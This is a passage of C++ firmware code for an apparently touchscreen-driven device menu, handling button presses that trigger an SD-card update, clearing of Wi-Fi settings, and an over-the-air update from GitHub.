      soundPlay(SoundFx::Select);
      performSDUpdate();
    }
    else if (checkButton(x, y, BUTTON2_X, BUTTON2_Y+78, BUTTON_WIDTH, 28)) {
      soundPlay(SoundFx::Select); settingsClearWifi(); drawMenu();
    }
    else if (checkButton(x, y, BUTTON2_X, BUTTON2_Y, BUTTON_WIDTH, BUTTON_HEIGHT)) {
      soundPlay(SoundFx::Select);
      performGitHubOTAUpdate(); // Mark 1.30
    }
    if (feature_exit_requested) return; // exit inside flow; dispatcher exits
    delay(200);
  }
  delay(5); // Mark 1.33 idle yield (audit 32)
}
}
